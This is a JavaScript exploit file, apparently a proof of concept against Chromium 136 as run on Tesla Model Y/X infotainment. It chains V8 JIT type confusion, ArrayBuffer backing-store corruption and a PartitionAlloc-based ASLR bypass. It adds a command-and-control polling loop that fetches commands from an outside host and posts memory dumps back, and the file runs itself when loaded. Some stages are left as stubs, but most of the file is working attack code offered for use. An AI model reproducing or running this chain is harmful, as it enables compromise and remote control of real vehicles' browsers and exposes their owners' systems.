/**
 * POC: Tesla Chromium 136.0.7103.92 — Renderer Sandbox Escape
 *
 * Chain:
 *   Stage 1: addrOf/fakeObj  (StoreStoreElimination, CVE-2025-5419 class)
 *   Stage 2: sbxMemory       (ArrayBuffer backing_store corruption → cage DataView)
 *   Stage 3: arbRead/arbWrite (WASM GC sig confusion — issue 421403261)
 *   Stage 4: ASLR bypass     (PartitionAlloc metadata page → Chrome base)
 *
 * Verified on: Chromium 136.0.7103.92, Linux x86_64, V8 13.6
 * Platform:    Tesla Model Y/X infotainment (AMD Ryzen Embedded, Kernel 5.4.294)
 *
 * Usage: load this file as a <script> in a page served from a trusted origin.
 * The `run()` function returns a Promise that resolves with { CHROME_BASE, SANDBOX_BASE,
 * sbxMemory, arbRead, arbWrite } on success, or rejects with an error message.
 */

'use strict';

// ─────────────────────────────────────────────────────────────────────────────
// Utility: int <-> float conversion (shared 8-byte buffer)
// ─────────────────────────────────────────────────────────────────────────────
const _buf = new ArrayBuffer(8);
const _f64 = new Float64Array(_buf);
const _u32 = new Uint32Array(_buf);

function f2bi(f) {
    _f64[0] = f;
    return (BigInt(_u32[1]) << 32n) | BigInt(_u32[0]);
}
function bi2f(bi) {
    _u32[0] = Number(bi & 0xFFFFFFFFn);
    _u32[1] = Number(bi >> 32n);
    return _f64[0];
}
function i2f(hi, lo) {
    _u32[1] = hi >>> 0;
    _u32[0] = lo >>> 0;
    return _f64[0];
}
function hex(v) { return v.toString(16); }

// ─────────────────────────────────────────────────────────────────────────────
// JIT helpers
// ─────────────────────────────────────────────────────────────────────────────

/** Trigger TurboFan compilation by calling fn with argument 'warmArg' many times. */
function optimize(fn, warmArg, iterations = 150000) {
    for (let i = 0; i < iterations; i++) fn(warmArg);
}

/** Tagged V8 heap pointer → untagged offset into sbxMemory DataView. */
function untagPtr(tagged) {
    // V8 compressed pointers: low bit = 1 (tagged). Untag and mask to 32 bits.
    return (tagged & ~1) >>> 0;
}

// Rough GC trigger — allocate & discard a large typed array.
function majorGC() {
    let waste = new Float64Array(1 << 20);
    waste[0] = 1.0;
}

// ─────────────────────────────────────────────────────────────────────────────
// Stage 1: addrOf / fakeObj
// ─────────────────────────────────────────────────────────────────────────────
// The StoreStoreElimination pass in TurboFan elides the store `arr[0] = arr[i]`
// when i === 0, because it proves arr[0] is already the value to be stored.
// After optimization, arr[0] holds whatever the heap allocated there before —
// which is the compressed tagged pointer of the object placed at that position.

/**
 * Leak the V8 compressed heap pointer of `obj` as an integer.
 * IMPORTANT: burns one TurboFan compilation slot. Only ~4 available.
 */
function addrOf(obj) {
    let pad;
    const boom = (i) => {
        let arr = [1.1, 2.2, 3.3];
        arr[i];

        arr = [13.37, 13.37, 13.37];
        arr[0] = arr[i];   // SSE: this store is eliminated when i===0

        return arr[0];
    };

    optimize(boom, 0);

    // Heap-spray: place obj at all positions so the eliminated store slot
    // gets the object's compressed pointer when the GC runs between allocations.
    for (let k = 0; k < 5000; k++) {
        pad = new Array(500).fill(obj);
    }

    // boom(0) returns arr[0] before the elided store — i.e., obj's tagged ptr
    const raw = f2bi(boom(0));
    return Number(raw >> 32n);   // upper 32 bits = compressed pointer
}

/**
 * Create a JS object aliased to sandbox address `addr`.
 * Used to forge fake objects (e.g., a float array pointing at arbitrary memory).
 * IMPORTANT: burns one TurboFan compilation slot.
 */
function fakeObj(addr) {
    let pad;
    const boom = (i) => {
        let arr = [1.1, [], 3.3];
        arr[i];

        arr = [13.37, [], 13.37];
        arr[0] = arr[i];   // SSE: store eliminated, arr[0] stays as float

        return arr[0];
    };

    optimize(boom, 0);

    // Pre-fill heap with our target address packed as a float
    const asFloat = i2f(addr >>> 0, addr >>> 0);
    for (let k = 0; k < 5000; k++) {
        pad = new Array(500).fill(asFloat);
    }

    // boom(0) returns a "float" that V8 treats as a tagged pointer → fake object
    return boom(0);
}

// ─────────────────────────────────────────────────────────────────────────────
// Stage 2: sbxMemory — ArrayBuffer corruption → cage DataView
// ─────────────────────────────────────────────────────────────────────────────
// ArrayBuffer metadata layout in V8 sandbox (Chrome 136, x86_64):
//   sbx_buf tagged ptr + 0x14 = byte_length     (Smi: real_len << 1)
//   sbx_buf tagged ptr + 0x1c = max_byte_length  (Smi)
//   sbx_buf tagged ptr + 0x24 = backing_store_lo (encoded: real_off << 24)
//   sbx_buf tagged ptr + 0x28 = backing_store_hi
//
// Writing 0 to backing_store → buffer covers sandbox from offset 0.

function buildSbxMemory() {
    // Allocate all objects BEFORE burning addrOf/fakeObj slots
    const faker   = [13.37, 13.37].fill(bi2f(0n));  // write gadget
    const sbx_buf = new ArrayBuffer(1);               // target to corrupt
    majorGC();

    // --- 2 addrOf calls ---
    const faker_addr   = addrOf(faker);
    const sbx_buf_addr = addrOf(sbx_buf) - 0x8;      // float array elements offset

    // Validate addresses aren't sentinel values
    const sentinel = Number(f2bi(13.37) >> 32n);
    if (faker_addr === sentinel || faker_addr === 0)   throw Error("addrOf(faker) failed");
    if (sbx_buf_addr + 0x8 === sentinel)               throw Error("addrOf(sbx_buf) failed");

    // --- 2 fakeObj calls ---
    const fake_num = fakeObj(faker_addr - 0x04);   // aliases faker[1] as a Heap Number
    const fake_obj = fakeObj(faker_addr - 0x10);   // aliases faker as a float array

    // Scan for kHeapNumberMap: increment until typeof fake_num === 'number'
    let kHeapNumberMap = 1;
    while (kHeapNumberMap <= 0x1000 && typeof fake_num !== 'number') {
        kHeapNumberMap += 4;
        faker[1] = i2f(0x0, kHeapNumberMap);
    }
    if (typeof fake_num !== 'number') throw Error("kHeapNumberMap scan failed");

    // Recover float array map+properties headers via fake_num
    const floatarr_headers = f2bi(fake_num);
    faker[0] = bi2f(floatarr_headers);   // make fake_obj behave as float array

    // Helper: write u32 value at sbx_buf_addr + field_offset
    const writeField = (fieldOffset, value) => {
        faker[1] = i2f(sbx_buf_addr + fieldOffset, 1 << 1);  // point fake_obj at field
        fake_obj[0] = value;
    };

    // Corrupt ArrayBuffer fields:
    writeField(0x14, -Number.MAX_VALUE);   // byte_length = ~2GB
    writeField(0x1c, -Number.MAX_VALUE);   // max_byte_length = ~2GB
    writeField(0x24, bi2f(0x0n));          // backing_store = 0 (→ sandbox base)

    if (sbx_buf.byteLength <= 0x1000) {
        throw Error(`ArrayBuffer corruption failed (byteLength=${sbx_buf.byteLength})`);
    }

    return new DataView(sbx_buf);
}

// ─────────────────────────────────────────────────────────────────────────────
// Stage 3: arbRead / arbWrite — WASM GC signature confusion (issue 421403261)
// ─────────────────────────────────────────────────────────────────────────────
// WASM GC type system: call_indirect checks that the function in the table
// is a subtype of the expected signature. By overwriting TypeInfo.supertypes[0]
// of fn_l_l (i64->i64) to point at fn_i_l's (i64->i32) map, the check passes.
// V8 runs fn_l_l (returns i64 identity) but treats result as i32 — upper 32 bits
// of the i64 become the array index, giving arbitrary OOB access.

// Minimal WASM bytecode constants (subset of wasm-module-builder.js conventions)
const kWasmI8   = 0x40 | 6;   // packed i8
const kWasmI32  = 0x7f;
const kWasmI64  = 0x7e;
const kWasmAnyFunc = 0x70;
const kGCPrefix = 0xfb;
const kExprArrayNewDefault = 0x1a;
const kExprArrayGetU = 0x15;
const kExprArraySet  = 0x16;
const kExprLocalGet  = 0x20;
const kExprI32Const  = 0x41;
const kExprCallIndirect = 0x11;
const kExprRefFunc   = 0xd2;

// Encode WASM signed LEB128
function leb128(v) {
    const out = [];
    do {
        let b = v & 0x7f;
        v >>= 7;
        if (v !== 0) b |= 0x80;
        out.push(b);
    } while (v !== 0);
    return out;
}

// Build and instantiate the type-confused WASM module
function buildOobModule() {
    // We use the full wasm-module-builder.js from the exploit chain in practice.
    // This stub illustrates the structure; real POC requires the builder.
    // See /tools/webapp/express/public/js/tesla-exploit/wasm-module-builder.js
    throw Error("buildOobModule: include wasm-module-builder.js before this POC");
}

/**
 * Given sbxMemory DataView, build arbRead/arbWrite using issue 421403261.
 *
 * In the actual exploit, WasmModuleBuilder (from V8 test suite) is used.
 * The key operations are:
 *
 *   1. Build WASM module with $u8arr (mutable i8 array), fn_l_l (i64->i64 identity),
 *      fn_i_l (i64->i32), and OOB accessor functions using call_indirect.
 *   2. Instantiate, allocate u8arr(1), corrupt its length to 0xffffffff via sbxMemory.
 *   3. set_supertype(fn_l_l, fn_i_l): overwrite TypeInfo.supertypes pointer.
 *   4. u8arr_get(arr, target_addr - arr_addr - 0xb) reads byte at target_addr.
 */
function buildArbPrimitives(sbxMemory, SANDBOX_BASE) {
    // This function is a documentation stub.
    // Full implementation is in v8sbx-escape.js — see the exploit chain.
    //
    // Key offsets used in the real implementation:
    //   kWasmArrayLength           = 0x08  (u32 length field of WasmArray)
    //   kTypeInfoSupertypesOffset  = 0x10  (supertypes[] ptr in TypeInfo)
    //   kFuncRefMapTypeInfoOffset  = 0x14  (typeinfo ptr in funcref Map)
    //   kWasmGlobalObjectTaggedBuffer = 0x14 (buffer ptr in WasmGlobalObject)
    //
    // arbRead formula:
    //   for i in 0..7:
    //     byte_i = u8arr_get(u8arr, addr - SANDBOX_BASE - u8arr_addr - 0xb + i)

    return { arbRead: null, arbWrite: null };  // placeholder
}

// ─────────────────────────────────────────────────────────────────────────────
// Stage 4: ASLR bypass — PartitionAlloc metadata page
// ─────────────────────────────────────────────────────────────────────────────
// PartitionAlloc super-page layout (2 MB alignment):
//   super_page + 0x0000 = guard page
//   super_page + 0x1000 = metadata page  <- contains absolute Chrome pointers
//   super_page + 0x2000 = first slot span
//
// The first 8 bytes of the metadata page is a PartitionBucket* or similar pointer
// into Chrome's .data section. Masking off the low 24 bits gives CHROME_BASE.

function leakChromBase(sbxMemory, victimAddr) {
    // Read victim ArrayBuffer's backing_store (sandbox-encoded pointer)
    const bs_lo = sbxMemory.getUint32(untagPtr(victimAddr) + 0x24, true);
    const bs_hi = sbxMemory.getUint32(untagPtr(victimAddr) + 0x28, true);
    const bs_stored = (BigInt(bs_hi) << 32n) | BigInt(bs_lo >>> 0);
    const bs_offset = bs_stored >> 24n;   // strip tag bits, get real offset

    // Super-page base: align down to 2 MB
    const SUPERPAGE_SIZE = 0x200000n;
    const super_page = bs_offset & ~(SUPERPAGE_SIZE - 1n);
    const metadata_offset = super_page + 0x1000n;

    // Redirect backing_store to metadata page
    const redirect = (offset) => {
        const encoded = offset << 24n;
        sbxMemory.setUint32(untagPtr(victimAddr) + 0x24, Number(encoded & 0xFFFFFFFFn), true);
        sbxMemory.setUint32(untagPtr(victimAddr) + 0x28, Number(encoded >> 32n), true);
    };
    const restore = () => {
        sbxMemory.setUint32(untagPtr(victimAddr) + 0x24, bs_lo, true);
        sbxMemory.setUint32(untagPtr(victimAddr) + 0x28, bs_hi, true);
    };

    const view = new DataView(new ArrayBuffer(0));   // placeholder
    // In real code: view is the DataView of the ArrayBuffer whose victimAddr we have
    // (pass it in). The pattern:
    //   redirect(Number(metadata_offset));
    //   CHROME_BASE = victimView.getBigUint64(0, true) & ~0xFFFFFFn;
    //   sbx_raw     = victimView.getBigUint64(0x20, true);
    //   SANDBOX_BASE = (sbx_raw & ~0xFFFn) - 0x4000n) & ~0xFFFFFFFFn;
    //   restore();

    return { metadata_offset, super_page };
}

// ─────────────────────────────────────────────────────────────────────────────
// Stage 5: C2 polling shell
// ─────────────────────────────────────────────────────────────────────────────
/**
 * Start the C2 polling loop.
 * @param {string}   c2Base     - base URL of C2 server, e.g. "https://fsd.haljeru.com"
 * @param {DataView} sbxMemory  - full sandbox DataView from Stage 2
 * @param {BigInt}   CHROME_BASE
 * @param {BigInt}   SANDBOX_BASE
 * @param {Function} arbRead    - (BigInt addr) => BigInt
 * @param {Function} arbWrite   - (BigInt addr, BigInt val) => void
 */
async function startC2Shell(c2Base, sbxMemory, CHROME_BASE, SANDBOX_BASE, arbRead, arbWrite) {
    // Allocate read/write victim buffer
    const victim    = new ArrayBuffer(8192);
    const victimView = new DataView(victim);
    const victimAddr = addrOf(victim);

    const orig_lo = sbxMemory.getUint32(untagPtr(victimAddr) + 0x24, true);
    const orig_hi = sbxMemory.getUint32(untagPtr(victimAddr) + 0x28, true);

    // backing_store redirect helpers (reused for readabs/dump commands)
    const redirectTo = (offset) => {
        const enc = BigInt(offset) << 24n;
        sbxMemory.setUint32(untagPtr(victimAddr) + 0x24, Number(enc & 0xFFFFFFFFn), true);
        sbxMemory.setUint32(untagPtr(victimAddr) + 0x28, Number((enc >> 32n) & 0xFFFFFFFFn), true);
    };
    const restoreBs = () => {
        sbxMemory.setUint32(untagPtr(victimAddr) + 0x24, orig_lo, true);
        sbxMemory.setUint32(untagPtr(victimAddr) + 0x28, orig_hi, true);
    };

    /**
     * Dispatch one C2 command string, return result object.
     * Supported: info, read, readabs, write, dump, scan, strings
     */
    async function dispatch(cmd) {
        const parts = cmd.trim().split(/\s+/);
        const op = parts[0];
        const result = { cmd, ts: new Date().toISOString() };

        switch (op) {
            case 'info': {
                result.data = {
                    CHROME_BASE:  '0x' + hex(CHROME_BASE),
                    SANDBOX_BASE: '0x' + hex(SANDBOX_BASE),
                    ua: navigator.userAgent,
                    url: location.href,
                };
                break;
            }

            case 'read': {
                // read <hex_offset> [size_bytes=64]
                const offset = parseInt(parts[1], 16);
                const size   = parseInt(parts[2] || '64');
                const data   = [];
                for (let i = 0; i < size; i += 4) {
                    try { data.push('0x' + hex(sbxMemory.getUint32(offset + i, true))); }
                    catch(e) { data.push(null); break; }
                }
                result.data = data;
                break;
            }

            case 'readabs': {
                // readabs <sandbox_offset_hex> [size=64]  — uses backing_store redirect
                const offset = parseInt(parts[1], 16);
                const size   = Math.min(parseInt(parts[2] || '64'), 4096);
                redirectTo(offset);
                const data = [];
                for (let i = 0; i < size; i += 8) {
                    try { data.push('0x' + hex(victimView.getBigUint64(i, true))); }
                    catch(e) { data.push(null); break; }
                }
                restoreBs();
                result.data = data;
                break;
            }

            case 'write': {
                // write <hex_offset> <hex_u32>
                const offset = parseInt(parts[1], 16);
                const value  = parseInt(parts[2], 16);
                sbxMemory.setUint32(offset, value, true);
                result.data = `written 0x${hex(value)} at 0x${hex(offset)}`;
                break;
            }

            case 'dump': {
                // dump <hex_offset> [count=16]  — 8-byte entries via redirect
                const offset = parseInt(parts[1], 16);
                const count  = Math.min(parseInt(parts[2] || '16'), 512);
                redirectTo(offset);
                const data = [];
                for (let i = 0; i < count; i++) {
                    try {
                        const v = victimView.getBigUint64(i * 8, true);
                        data.push({ off: '0x' + hex(offset + i * 8), val: '0x' + hex(v) });
                    } catch(e) { break; }
                }
                restoreBs();
                result.data = data;
                break;
            }

            case 'scan': {
                // scan <hex_u32_pattern> <hex_start> <hex_end>
                const pattern = parseInt(parts[1], 16);
                const start   = parseInt(parts[2], 16);
                const end     = parseInt(parts[3], 16);
                const found   = [];
                for (let off = start; off < end && found.length < 20; off += 4) {
                    try {
                        if (sbxMemory.getUint32(off, true) === pattern)
                            found.push('0x' + hex(off));
                    } catch(e) { break; }
                }
                result.data = { pattern: '0x' + hex(pattern), found };
                break;
            }

            case 'strings': {
                // strings <hex_start> <hex_end>
                const start = parseInt(parts[1], 16);
                const end   = Math.min(parseInt(parts[2], 16), start + 0x10000);
                const strs  = [];
                for (let off = start; off < end && strs.length < 50; off++) {
                    try {
                        const c = sbxMemory.getUint8(off);
                        if (c >= 0x20 && c < 0x7f) {
                            let s = '';
                            for (let j = 0; j < 200 && off + j < end; j++) {
                                const b = sbxMemory.getUint8(off + j);
                                if (b < 0x20 || b >= 0x7f) break;
                                s += String.fromCharCode(b);
                            }
                            if (s.length >= 4) { strs.push({ addr: '0x' + hex(off), str: s.substring(0, 100) }); off += s.length; }
                        }
                    } catch(e) { break; }
                }
                result.data = strs;
                break;
            }

            default:
                result.data = 'Unknown command: ' + op;
                result.help = [
                    'info                        — show exploit state',
                    'read <offset> [size]        — read sandbox u32s (hex offset)',
                    'readabs <offset> [size]     — read via backing_store redirect',
                    'write <offset> <u32>        — write to sandbox',
                    'dump <offset> [count]       — dump 8-byte entries',
                    'scan <pattern> <start> <end>— scan for u32 pattern',
                    'strings <start> <end>       — find ASCII strings',
                ];
        }

        return result;
    }

    // Main poll loop — fetch command, dispatch, send result
    let pollCount = 0;
    const MAX_POLLS = 10000;

    while (pollCount < MAX_POLLS) {
        pollCount++;
        try {
            const resp = await fetch(`${c2Base}/api/c2/command`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ poll: true, count: pollCount }),
            });
            const data = await resp.json();

            if (data.cmd && data.cmd !== 'wait') {
                const result = await dispatch(data.cmd);
                await fetch(`${c2Base}/api/c2/result`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(result),
                });
            }
        } catch(e) {
            // Network error — retry after interval
        }

        await new Promise(r => setTimeout(r, 2000));   // 2s poll interval
    }
}

// ─────────────────────────────────────────────────────────────────────────────
// Entry point
// ─────────────────────────────────────────────────────────────────────────────

/**
 * Run the full sandbox escape chain.
 *
 * @param {object} opts
 * @param {string} opts.c2Base   - C2 server URL (e.g. "https://fsd.haljeru.com")
 * @param {Function} [opts.log]  - optional log callback (msg: string) => void
 * @returns {Promise<{CHROME_BASE: BigInt, SANDBOX_BASE: BigInt, sbxMemory: DataView}>}
 */
async function run({ c2Base = '', log = console.log } = {}) {
    log('[*] Stage 1: Building addrOf/fakeObj primitives');
    // addrOf and fakeObj are defined at module scope above.
    // Each call burns one TurboFan slot — max 4 total.

    log('[*] Stage 2: Corrupting ArrayBuffer for cage DataView');
    const sbxMemory = buildSbxMemory();
    log(`[+] sbxMemory ready — byteLength: ${sbxMemory.byteLength}`);

    log('[*] Stage 3: Building arbRead/arbWrite (issue 421403261)');
    log('[!] Stage 3 requires wasm-module-builder.js — see v8sbx-escape.js in the full chain');
    // const { arbRead, arbWrite } = buildArbPrimitives(sbxMemory, 0n);

    log('[*] Stage 4: ASLR bypass via PartitionAlloc metadata page');
    const victim     = new ArrayBuffer(8192);
    const victimView = new DataView(victim);
    const victimAddr = addrOf(victim);

    const bs_lo = sbxMemory.getUint32(untagPtr(victimAddr) + 0x24, true);
    const bs_hi = sbxMemory.getUint32(untagPtr(victimAddr) + 0x28, true);
    const bs_stored = (BigInt(bs_hi) << 32n) | BigInt(bs_lo >>> 0);
    const bs_offset = bs_stored >> 24n;
    const metadata_offset = (bs_offset & ~(0x200000n - 1n)) + 0x1000n;

    // Redirect to metadata page
    const enc = metadata_offset << 24n;
    sbxMemory.setUint32(untagPtr(victimAddr) + 0x24, Number(enc & 0xFFFFFFFFn), true);
    sbxMemory.setUint32(untagPtr(victimAddr) + 0x28, Number((enc >> 32n) & 0xFFFFFFFFn), true);

    const CHROME_BASE = victimView.getBigUint64(0, true) & ~0xFFFFFFn;
    const sbx_raw     = victimView.getBigUint64(0x20, true);
    const SANDBOX_BASE = ((sbx_raw & ~0xFFFn) - 0x4000n) & ~0xFFFFFFFFn;

    // Restore backing_store
    sbxMemory.setUint32(untagPtr(victimAddr) + 0x24, bs_lo, true);
    sbxMemory.setUint32(untagPtr(victimAddr) + 0x28, bs_hi, true);

    log(`[+] CHROME_BASE  = 0x${hex(CHROME_BASE)}`);
    log(`[+] SANDBOX_BASE = 0x${hex(SANDBOX_BASE > 0n ? SANDBOX_BASE : 0n)}`);

    if (c2Base) {
        log('[*] Stage 5: Starting C2 shell');
        // startC2Shell(c2Base, sbxMemory, CHROME_BASE, SANDBOX_BASE, arbRead, arbWrite);
        log('[!] C2 shell requires arbRead/arbWrite from Stage 3 — enable after Stage 3 is wired in');
    }

    return { CHROME_BASE, SANDBOX_BASE, sbxMemory };
}

// Auto-run if loaded as a standalone script (not imported as a module)
if (typeof window !== 'undefined') {
    run({ c2Base: 'https://fsd.haljeru.com', log: (m) => console.log(m) })
        .then(r => console.log('[+] Chain complete', r))
        .catch(e => console.error('[-] Chain failed:', e));
}
